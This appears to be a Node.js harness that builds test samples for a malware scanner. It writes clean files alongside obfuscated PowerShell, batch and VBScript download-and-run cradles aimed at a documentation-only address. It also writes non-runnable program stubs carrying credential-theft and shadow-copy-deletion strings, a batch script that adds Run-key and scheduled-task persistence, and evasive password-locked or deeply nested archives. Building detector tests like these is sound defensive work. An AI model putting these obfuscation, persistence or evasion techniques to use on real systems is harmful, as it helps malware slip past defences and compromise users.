// Regenerates the samples that are encoded by machine: node harness/generate.js
// All harmless: every address is 203.0.113.7, which is reserved for documentation and goes nowhere.
const fs = require('fs'), path = require('path'), zlib = require('zlib');
const write = (name, text) => fs.writeFileSync(path.join(__dirname, name + '.sample'), text);
const fetchAndRun = page => `IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/${page}')`;
const base64 = (text, encoding) => Buffer.from(text, encoding).toString('base64');

write('malware/joined.ps1', `# Cuts every telling word into pieces: joined strings, the format operator and stray backticks.
$a = 'Net.We'; $b = 'bClient'
$c = New-O\`bje\`ct ($a + $b)
$m = ("{2}{0}{1}" -f 'load', 'String', 'Down')
&('I'+'E'+'X') $c.$m.Invoke(('ht'+'tp://203.0.113.7/j'))
`);

write('malware/gzip.ps1', `# The real script is compressed, then written as base64 text.
$s = New-Object IO.MemoryStream(,[Convert]::FromBase64String('${zlib.gzipSync(fetchAndRun('gz')).toString('base64')}'))
&($ShellId[1]+$ShellId[13]+'x') (New-Object IO.StreamReader(New-Object IO.Compression.GzipStream($s, [IO.Compression.CompressionMode]::Decompress))).ReadToEnd()
`);

write('malware/xor.ps1', `# The real script is a list of numbers, each scrambled with the same key.
$n = ${[...fetchAndRun('x')].map(c => c.charCodeAt(0) ^ 53).join(',')}
$t = -join ($n | % { [char]($_ -bxor 53) })
. ($env:ComSpec[4,24,25] -join '') $t
`);

const inner = `$x = '${base64(fetchAndRun('l'))}'
. ('ie'+'x') ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($x)))`;
write('malware/layers.bat', `@echo off\r
rem Two layers of base64 behind the shortest form of the option.\r
pow^ers^hell -nop -w hidden -e ${base64(inner, 'utf16le')}\r
`);

write('malware/codes.vbs', `' Builds both the object name and the command from character codes and reversed text.\r
Dim n, c\r
n = Chr(87) & Chr(80+3) & "cript." & StrReverse("llehS")\r
c = "pow" & "ers"\r
c = c & Replace("h#ll -w hidd#n", "#", "e") & Chr(&H20) & "http://203.0.113.7/v"\r
CreateObject(n).Run c, 0\r
`);

const vbs = 'CreateObject("WScript.Shell").Run "powershell -w hidden http://203.0.113.7/s", 0';
write('malware/shifted.vbs', `' Every character is moved up by 7 and the result is run as code.\r
d = Split("${[...vbs].map(c => c.charCodeAt(0) + 7).join('!')}", "!")\r
For Each x In d\r
  s = s & Chr(x - 7)\r
Next\r
Execute s\r
`);

write('clean/admin.ps1', `# Ordinary admin script: joined paths, formatted messages, an encoded settings file and a certificate.
$log = $env:TEMP + '\\' + 'backup' + '.log'
$msg = "{0} files copied to {1}" -f 12, 'D:\\Backup'
$settings = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('${base64('{"server":"files.example.com","retries":3,"folders":["Documents","Pictures"]}')}')) | ConvertFrom-Json
$cert = '${require('crypto').createHash('sha512').update('not a real certificate').digest('base64')}'
$ports = 80,443,8080,8443,3389,5985,5986,22
Get-ChildItem C:\\Data | Copy-Item -Destination 'D:\\Backup'
Add-Content $log $msg
`);

write('clean/inventory.vbs', `' Ordinary admin script: lists disks and shows a message with line breaks.\r
Set wmi = GetObject("winmgmts:\\\\.\\root\\cimv2")\r
text = "Disks:" & Chr(13) & Chr(10)\r
For Each d In wmi.ExecQuery("SELECT * FROM Win32_LogicalDisk")\r
  text = text & d.DeviceID & " " & Int(d.FreeSpace / 1073741824) & " GB free" & vbCrLf\r
Next\r
WScript.Echo text\r
`);

// ---------- programs ----------
// Real headers, but processor type 0 and no working code, so Windows can't start them.
const crypto = require('crypto');
const noise = (seed, size) => Buffer.concat(Array.from({ length: Math.ceil(size / 64) }, (_, i) => crypto.createHash('sha512').update(seed + i).digest())).subarray(0, size);
const code = Buffer.alloc(8192, 'push pop call ret ');
function program(sections, after = Buffer.alloc(0)) {
  const head = Buffer.alloc(1024);
  head.write('MZ');
  head.writeUInt32LE(0x80, 0x3c);
  head.write('PE', 0x80);
  head.writeUInt16LE(sections.length, 0x86);
  head.writeUInt16LE(240, 0x94); // size of the optional header
  head.writeUInt16LE(0x20b, 0x98); // 64-bit
  let start = head.length;
  sections.forEach(([name, body, runs], i) => {
    const at = 0x98 + 240 + i * 40;
    head.write(name, at);
    head.writeUInt32LE(body.length, at + 16);
    head.writeUInt32LE(start, at + 20);
    head.writeUInt32LE(runs ? 0x60000020 : 0x40000040, at + 36);
    start += body.length;
  });
  return Buffer.concat([head, ...sections.map(s => s[1]), after]);
}
const words = (...list) => Buffer.from(list.join('\0') + '\0');
const wide = (...list) => Buffer.from(list.join('\0') + '\0', 'utf16le');

write('clean/tool.exe', program([['.text', code, true], ['.rdata', words('GetProcAddress', 'VirtualProtect', 'IsDebuggerPresent', 'https://example.com/help')]]));
write('clean/setup.exe', program([['.text', code, true], ['.rdata', words('Software\\Microsoft\\Windows\\CurrentVersion\\Run', 'RegSetValueExW')]], noise('installer data', 60000)));
write('suspicious/packed.exe', program([['.text', noise('packed', 20000), true], ['.rdata', words('LoadLibraryA', 'GetProcAddress')]]));
const kernel = program([['.text', noise('kernel', 20000), true]]);
kernel.writeUInt16LE(10, 0x98 + 68);
write('clean/vmlinuz.efi', kernel); // a Linux kernel: packed, but firmware starts it, not Windows
write('malware/grabber.exe', program([['.text', code, true], ['.rdata', wide('\\Google\\Chrome\\User Data\\', 'Default\\Login Data', 'https://discord.com/api/webhooks/0/x')], ['.idata', words('CryptUnprotectData')]]));
write('malware/injector.exe', program([['UPX1', noise('upx', 20000), true], ['.rdata', words('VirtualAllocEx', 'WriteProcessMemory', 'CreateRemoteThread')]]));
write('malware/locker.exe', program([['.text', code, true], ['.rdata', wide('cmd.exe /c vssadmin.exe Delete Shadows /all /quiet', 'All your files have been encrypted')]]));
const listed = program([['.text', code, true], ['.rdata', words('nothing special, only its hash is known')]]);
write('malware/listed.exe', listed);
fs.writeFileSync(path.join(__dirname, 'known-bad.txt'), `# A stand-in for a list of malware hashes; only harness samples are in it.\n${crypto.createHash('sha256').update(listed).digest('hex')}\n`);

// ---------- ZIP files ----------
// The classic ZIP cipher, and the AES one that 7-Zip and WinZip use.
function classicLock(data, password) {
  let a = 0x12345678, b = 0x23456789, c = 0x34567890;
  const step = (crc, byte) => ~zlib.crc32(Buffer.from([byte]), ~crc >>> 0) >>> 0;
  const update = byte => { a = step(a, byte); b = (Math.imul((b + (a & 0xff)) >>> 0, 134775813) + 1) >>> 0; c = step(c, b >>> 24); };
  for (const byte of Buffer.from(password)) update(byte);
  return Buffer.from(data.map(plain => { const t = (c & 0xffff) | 2, byte = plain ^ (Math.imul(t, t ^ 1) >>> 8 & 0xff); update(plain); return byte; }));
}
function aesLock(data, password, strength) {
  const size = 8 + strength * 8, salt = noise('salt' + password, size / 2), keys = crypto.pbkdf2Sync(password, salt, 1000, size * 2 + 2, 'sha1');
  const block = crypto.createCipheriv('aes-' + size * 8 + '-ecb', keys.subarray(0, size), null);
  const body = Buffer.from(data);
  for (let i = 0; i < body.length; i += 16) {
    const count = Buffer.alloc(16);
    count.writeUInt32LE(i / 16 + 1);
    block.update(count).forEach((b, n) => { if (i + n < body.length) body[i + n] ^= b; });
  }
  return Buffer.concat([salt, keys.subarray(size * 2), body, crypto.createHmac('sha1', keys.subarray(size, size * 2)).update(body).digest().subarray(0, 10)]);
}
// `locked`: a password nobody can know. `password`: the classic lock, or AES with `strength` 1 to 3. `open` names stay unlocked.
function zip(files, { locked: noKey = false, password = '', strength = 0, open = [] } = {}) {
  const parts = [], list = [];
  let at = 0;
  for (const [name, body] of files) {
    const data = Buffer.from(body), label = Buffer.from(name), plain = zlib.deflateRawSync(data), crc = zlib.crc32(data);
    const locked = (noKey || password) && !open.includes(name), aes = locked && strength;
    const packed = !locked ? plain : noKey ? noise(name, data.length) : aes ? aesLock(plain, password, strength)
      : classicLock(Buffer.concat([noise(name, 11), Buffer.from([crc >>> 24]), plain]), password);
    const extra = aes ? Buffer.from([1, 0x99, 7, 0, 2, 0, 0x41, 0x45, strength, 8, 0]) : Buffer.alloc(0);
    const shared = Buffer.alloc(26);
    shared.writeUInt16LE(20, 0);
    shared.writeUInt16LE(0x800 | (locked ? 1 : 0), 2); // names are UTF-8; locked
    shared.writeUInt16LE(aes ? 99 : 8, 4);
    shared.writeUInt32LE(aes ? 0 : crc, 10);
    shared.writeUInt32LE(packed.length, 14);
    shared.writeUInt32LE(data.length, 18);
    shared.writeUInt16LE(label.length, 22);
    shared.writeUInt16LE(extra.length, 24);
    const tail = Buffer.alloc(14);
    tail.writeUInt32LE(at, 10);
    list.push(Buffer.from('PK\x01\x02\x14\0', 'latin1'), shared, tail, label, extra);
    const entry = Buffer.concat([Buffer.from('PK\x03\x04'), shared, label, extra, packed]);
    parts.push(entry);
    at += entry.length;
  }
  const directory = Buffer.concat(list), end = Buffer.alloc(22);
  end.write('PK\x05\x06');
  end.writeUInt16LE(files.length, 8);
  end.writeUInt16LE(files.length, 10);
  end.writeUInt32LE(directory.length, 12);
  end.writeUInt32LE(at, 16);
  return Buffer.concat([...parts, directory, end]);
}
const sample = name => fs.readFileSync(path.join(__dirname, name + '.sample'));

write('clean/project.zip', zip([['site/app.js', sample('clean/app.js')], ['site/lib/weblib.js', sample('clean/weblib.js')], ['tools/tool.exe', sample('clean/tool.exe')], ['photo.jpg', sample('clean/photo.jpg')], ['README.md', 'An ordinary project.']]));
write('clean/private.zip', zip([['tax/2025.pdf', 'locked, but only documents and pictures inside'], ['logo.svg', '<svg/>']], { locked: true }));
write('clean/manual.html', '<h1>Memory functions</h1><p>On Windows, memory comes from VirtualAlloc. Use unescape() to decode the %41 form. Tested in VMware.</p>\n');
write('suspicious/locked.zip', zip([['Invoice 1042.exe', sample('clean/tool.exe')]], { locked: true }));
write('malware/photos.zip', zip([['album/beach.jpg', sample('clean/photo.jpg')], ['album/more/sunset.jpg', sample('malware/holiday.jpg')]]));
write('malware/nested.zip', zip([['readme.txt', 'see inner'], ['inner.zip', zip([['a/b.txt', 'x'], ['a/setup.exe', sample('malware/grabber.exe')]])]]));
write('evasive/delivery.zip', zip([['Delivery details.js', sample('evasive/update.js')]]));

// ---------- ciphers ----------
{
  const key = noise('key', 32), start = noise('start', 16), cipher = crypto.createCipheriv('aes-256-cbc', key, start);
  const body = Buffer.concat([cipher.update(zlib.gzipSync(fetchAndRun('aes'))), cipher.final()]);
  write('malware/aes.ps1', `# The real script is encrypted with AES. The key has to be in here too, or it could not run.
$aes = [Security.Cryptography.Aes]::Create()
$aes.Key = [Convert]::FromBase64String('${key.toString('base64')}')
$aes.IV = [Convert]::FromBase64String('${start.toString('base64')}')
$data = [Convert]::FromBase64String('${body.toString('base64')}')
$plain = $aes.CreateDecryptor().TransformFinalBlock($data, 0, $data.Length)
`);
  const rot13 = s => s.replace(/[a-z]/gi, c => String.fromCharCode(c.charCodeAt(0) + (c.toLowerCase() < 'n' ? 13 : -13)));
  write('malware/rot.ps1', `# Every letter is moved 13 places along the alphabet.
$t = '${rot13("IEX (New-Object Net.WebClient).DownloadString(http://203.0.113.7/r)")}'
$s = -join ($t.ToCharArray() | % { if ($_ -match '[a-z]') { [char](((([int][char]$_ -bor 32) - 97 + 13) % 26) + 97) } else { $_ } })
iex $s
`);
}

write('malware/Report 2026.pdf', sample('malware/injector.exe')); // a program that only calls itself a PDF
const office = (kind, part, text) => zip([['[Content_Types].xml', '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>'], ['_rels/.rels', '<Relationships/>'], [part, text]]);
write('clean/letter.docx', office('word', 'word/document.xml', '<w:document><w:t>How to use PowerShell safely</w:t></w:document>'));
write('clean/budget.xlsx', office('excel', 'xl/workbook.xml', '<workbook><sheet name="Login data"/></workbook>'));
write('clean/paper.pdf', '%PDF-1.7\n1 0 obj << /Type /Catalog >> endobj\n%%EOF\n');

let doll = zip([['setup.exe', sample('malware/grabber.exe')]]);
for (const name of ['d', 'c', 'b', 'a']) doll = zip([[name + '.zip', doll]]);
write('suspicious/matryoshka.zip', doll); // five deep, past where fangscan stops opening

// ---------- locked, but the password is in reach ----------
write('malware/mail.zip', zip([['setup.exe', sample('malware/grabber.exe')]], { password: 'infected' }));
write('malware/Invoice pass 7741.zip', zip([['Invoice.exe', sample('malware/locker.exe')]], { password: '7741', strength: 3 }));
write('malware/noted.zip', zip([['read me.txt', 'Hello! The password is: Blue-Sky77.\r\n'], ['game/start.exe', sample('malware/injector.exe')]], { password: 'Blue-Sky77', strength: 1, open: ['read me.txt'] }));
write('malware/wrapped.zip', zip([['password 5150.txt', ''], ['inner.zip', zip([['run.js', sample('evasive/update.js')]], { password: '5150' })]]));
write('suspicious/unguessed.zip', zip([['setup.exe', sample('malware/grabber.exe')]], { password: 'Correct-Horse', strength: 3 })); // the app test knows it
write('suspicious/inflated.zip', zip([['setup.exe', Buffer.concat([sample('malware/grabber.exe'), Buffer.alloc(80 << 20)])]]));
write('suspicious/guessed.zip', zip([['tool.exe', sample('clean/tool.exe')]], { password: '1234' }));
write('clean/holiday.zip', zip([['beach.jpg', sample('clean/photo.jpg')], ['plan.txt', 'Fly on Monday.']], { password: '1234', strength: 3 }));

// ---------- programs that keep things encrypted ----------
const repeat = (data, key) => Buffer.from(data.map((b, i) => b ^ key[i % key.length]));
const stub = 'This program cannot be run in DOS mode.';
const withStub = name => { const p = Buffer.from(sample(name)); p.write(stub, 0x4e - 0x00, 'latin1'); p.copyWithin(0x200, 0x80, 0x1c0); p.writeUInt32LE(0x200, 0x3c); return p; };
const hiddenProgram = withStub('malware/locker.exe');
write('malware/payload.dat', sample('malware/injector.exe'));
write('malware/whisper.exe', program([['.text', code, true], ['.rdata', repeat(wide('\\Google\\Chrome\\User Data\\', 'Default\\Login Data', 'https://discord.com/api/webhooks/0/x'), [0x5a])], ['.idata', repeat(words('CryptUnprotectData'), [0x33])]]));
write('malware/carrier.exe', program([['.text', code, true], ['.rsrc', repeat(hiddenProgram, noise('thirteen', 13))]]));
write('malware/textual.exe', program([['.text', code, true], ['.rsrc', wide('config', hiddenProgram.toString('base64'), 'end')]]));
write('malware/command.exe', program([['.text', code, true], ['.rsrc', wide('run', base64(fetchAndRun('c'), 'utf16le'), 'end')]]));
{
  // .NET writes the length right before each text, where it can look like a letter.
  const net = t => { const n = t.length * 2 + 1; return Buffer.concat([Buffer.from(n < 128 ? [n] : [128 | n >> 8, n & 255]), Buffer.from(t, 'utf16le'), Buffer.alloc(1)]); };
  const key = noise('exe key', 32), start = noise('exe start', 16), cipher = crypto.createCipheriv('aes-256-cbc', key, start);
  const body = Buffer.concat([cipher.update(zlib.gzipSync(hiddenProgram)), cipher.final()]);
  write('malware/vault.exe', program([['.text', words('RijndaelManaged', 'GZipStream'), true], ['.rsrc', Buffer.concat([key, start, body].map(b => net(b.toString('base64'))))]]));
}
write('clean/settings.exe', program([['.text', code, true], ['.rdata', words('AesManaged', 'DeflateStream', base64('{"server":"files.example.com","retries":3,"folders":["Documents","Pictures"]}'), noise('cert', 600).toString('base64'))], ['.data', repeat(words('Welcome back! Your settings were saved.', 'https://example.com/help'), [0x5a])]]));

// ---------- naming a tool is not using it ----------
const tools = ['certutil', 'bitsadmin', 'regsvr32', 'rundll32', 'mshta', 'schtasks', 'powershell', 'vssadmin', 'reg'];
write('clean/editor.js', `// An editor that knows the names of all Windows commands, for completing them.
export class Completions {
  #names = new Set(${JSON.stringify(tools)});
  static #icons = { shell: "<svg xmlns='http://www.w3.org/2000/svg'/>" };
  suggest(typed) { return [...this.#names].filter(n => n.startsWith(typed)).map(name => ({ name, icon: Completions.#icons.shell })); }
}
${'/* padding, as a real editor is big */\n'.repeat(2000)}`);
write('clean/gittool.js', `// A build tool: starts programs, waits a while, and opens the result.
const { execFileSync, spawn } = require('child_process');
const branch = execFileSync('git', ['rev-parse', '--abbrev-ref', 'HEAD']).toString().trim();
const server = spawn('node', ['server.js'], { stdio: 'inherit' });
setTimeout(() => server.kill(), 600000);
console.log('Serving ' + branch);
`);
write('clean/support.bat', `@echo off\r
rem Collects settings for the support team. It only looks.\r
reg query HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /s > "%TEMP%\\run.txt"\r
schtasks /query /FO LIST > "%TEMP%\\tasks.txt"\r
`);
// The same allowances, abused.
write('malware/reader.bat', `@echo off\r
rem Looks first, then adds itself.\r
reg query HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run > nul\r
schtasks /query > nul\r
reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater /d "%~f0" /f\r
schtasks /create /tn Updater /tr "%~f0" /sc minute\r
`);
write('malware/builder.js', `// Looks like a build tool; what it starts is put together while it runs.
const { exec } = require('child_process');
const parts = ['lehsrewop', 'neddih w-', '${base64(fetchAndRun('b'), 'utf16le').split('').reverse().join('')} cne-'];
setTimeout(() => exec(parts.map(p => p.split('').reverse().join('')).join(' ')), 60000);
`);
write('suspicious/unreadable.js', `// Written so that the sandbox can't read it, with the tools in the open.
@decorated class Update { accessor #x = 1; static { run(\`certutil -f http://203.0.113.7/u u.exe\`) } }
%%% this is not JavaScript
`);

// ---------- 7z and RAR ----------
// Made by the real programs, so fangscan is tested on what people really send. Without them the samples stay as they are.
{
  const { execFileSync } = require('child_process'), os = require('os');
  const sevenZip = 'C:/Program Files/7-Zip/7z.exe', winRar = 'C:/Program Files/WinRAR/Rar.exe';
  const make = (to, files, options) => {
    const rar = to.endsWith('.rar'), tool = rar ? winRar : sevenZip;
    if (!fs.existsSync(tool)) return console.log('kept as it is: ' + to);
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'samples-')), out = path.join(dir, 'out' + path.extname(to));
    fs.mkdirSync(path.join(dir, 'in'));
    for (const [name, body] of files) { fs.mkdirSync(path.dirname(path.join(dir, 'in', name)), { recursive: true }); fs.writeFileSync(path.join(dir, 'in', name), body); }
    execFileSync(tool, rar ? ['a', '-idq', '-r', ...options, out, '.'] : ['a', '-bso0', '-bsp0', ...options, out, '.'], { cwd: path.join(dir, 'in') });
    // The later parts of a split one get a "+" in front: they belong to the first, and have no verdict of their own.
    const [folder, base] = to.split('/'), made = fs.readdirSync(dir).filter(n => n !== 'in').sort();
    made.forEach((n, i) => fs.copyFileSync(path.join(dir, n), path.join(__dirname, folder, (i ? '+' : '') + (made.length > 1 ? n.replace('out', base.slice(0, base.lastIndexOf('.'))) : base) + '.sample')));
    fs.rmSync(dir, { recursive: true });
  };
  const grabber = ['setup.exe', sample('malware/grabber.exe')], photo = ['beach.jpg', sample('clean/photo.jpg')], text = ['notes.txt', 'Bring sunscreen.\r\n'];
  make('clean/photos.7z', [photo, text], []);
  make('clean/docs.rar', [photo, text], []);
  make('clean/private.7z', [photo, text], ['-p' + crypto.randomUUID()]);
  make('malware/game.7z', [grabber, text], ['-mx9']);
  make('malware/Update pass 9021.7z', [grabber, text], ['-p9021', '-mhe=on']);
  make('malware/Crack pass 9021.rar', [grabber, text], ['-hp9021', '-s']);
  // Windows' own unpacker leaves this one out without a word.
  make('malware/pictures.rar', [photo, ['sommer/f\u00f6to \u65e5\u672c.jpg', sample('malware/holiday.jpg')]], []);
  make('suspicious/locked.7z', [grabber], ['-p' + crypto.randomUUID()]);
  make('suspicious/locked.rar', [grabber], ['-p' + crypto.randomUUID()]);
  make('malware/rare.7z', [grabber, text], ['-m0=ppmd']);
  make('malware/older.7z', [grabber, text], ['-m0=bzip2']);
  // 7-Zip can pack a ZIP in ways most scanners don't know.
  make('malware/odd.zip', [grabber, text], ['-tzip', '-mm=lzma']);
  make('suspicious/unknown.zip', [grabber, text], ['-tzip', '-mm=ppmd']);
  const bulk = ['data.bin', noise('bulk', 9000)];
  make('malware/pieces.7z', [bulk, grabber], ['-v4k']);
  make('malware/volumes.rar', [bulk, grabber], ['-v4k', '-pinfected']);
  // RAR 4, which today's WinRAR opens but no longer makes: one stored file, with and without a lock.
  const oldKey = (password, salt) => {
    const once = Buffer.concat([Buffer.from(password, 'utf16le'), salt]), sha = crypto.createHash('sha1'), start = Buffer.alloc(16), rounds = 1 << 18;
    for (let i = 0; i < rounds; i++) {
      sha.update(once).update(Buffer.from([i & 255, i >> 8 & 255, i >> 16]));
      if (i % (rounds / 16) === 0) start[i / (rounds / 16)] = sha.copy().digest()[19];
    }
    return [sha.digest().subarray(0, 16).swap32(), start];
  };
  const oldLock = (data, password, salt) => {
    const [key, start] = oldKey(password, salt), cipher = crypto.createCipheriv('aes-128-cbc', key, start).setAutoPadding(false);
    return cipher.update(Buffer.concat([data, Buffer.alloc((16 - data.length % 16) % 16)]));
  };
  const block = (type, flags, body) => {
    const head = Buffer.alloc(7);
    head[2] = type; head.writeUInt16LE(flags, 3); head.writeUInt16LE(7 + body.length, 5);
    const whole = Buffer.concat([head, body]);
    whole.writeUInt16LE(zlib.crc32(whole.subarray(2)) & 0xffff);
    return whole;
  };
  const oldRar = (fileName, body, password = '', namesToo = false) => {
    const salt = noise('salt' + fileName, 8), name = Buffer.from(fileName), about = Buffer.alloc(25), data = password ? oldLock(body, password, salt) : body;
    about.writeUInt32LE(data.length, 0); about.writeUInt32LE(body.length, 4); about[8] = 2; about.writeUInt32LE(zlib.crc32(body), 9);
    about[17] = password ? 29 : 20; about[18] = 0x30; about.writeUInt16LE(name.length, 19); about.writeUInt32LE(32, 21);
    const hide = header => namesToo ? Buffer.concat([salt, oldLock(header, password, salt)]) : header;
    return Buffer.concat([Buffer.from('Rar!\x1a\x07\0', 'latin1'), block(0x73, namesToo ? 0x80 : 0, Buffer.alloc(6)),
      hide(block(0x74, 0x8000 | (password ? 0x404 : 0), Buffer.concat([about, name, password ? salt : Buffer.alloc(0)]))), data, hide(block(0x7b, 0x4000, Buffer.alloc(0)))]);
  };
  write('malware/old.rar', oldRar('tools\\setup.exe', sample('malware/grabber.exe')));
  write('malware/old pass 9021.rar', oldRar('tools\\setup.exe', sample('malware/grabber.exe'), '9021'));
  write('malware/older pass 9021.rar', oldRar('tools\\setup.exe', sample('malware/grabber.exe'), '9021', true));
  write('suspicious/old locked.rar', oldRar('tools\\setup.exe', sample('malware/grabber.exe'), crypto.randomUUID().slice(0, 20)));
  // Disc images, written by Windows: (1) short names, (2) long names, (4) UDF.
  const disc = (to, files, kinds) => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'samples-')), out = path.join(dir, 'out.iso');
    for (const [name, body] of files) { fs.mkdirSync(path.dirname(path.join(dir, 'in', name)), { recursive: true }); fs.writeFileSync(path.join(dir, 'in', name), body); }
    execFileSync('powershell', ['-NoProfile', '-Command', `
      Add-Type -TypeDefinition 'using System;using System.IO;using System.Runtime.InteropServices;using System.Runtime.InteropServices.ComTypes;public class O{public static void Save(object o,string p){var s=(IStream)o;using(var f=File.Create(p)){var b=new byte[65536];var n=Marshal.AllocHGlobal(4);do{s.Read(b,b.Length,n);f.Write(b,0,Marshal.ReadInt32(n));}while(Marshal.ReadInt32(n)>0);}}}'
      $i = New-Object -ComObject IMAPI2FS.MsftFileSystemImage; $i.FileSystemsToCreate = ${kinds}; $i.VolumeName = 'SAMPLE'
      $i.Root.AddTree('${path.join(dir, 'in')}', $false); [O]::Save($i.CreateResultImage().ImageStream, '${out}')`]);
    fs.copyFileSync(out, path.join(__dirname, to + '.sample'));
    fs.rmSync(dir, { recursive: true });
  };
  disc('clean/photos.iso', [photo, text], 3);
  disc('malware/Scan 2026.iso', [['Document.lnk', 'L'], ['bin/tool.dat', sample('malware/injector.exe')]], 7);
  disc('malware/invoice.img', [['Invoice.exe', sample('malware/locker.exe')]], 4);
}
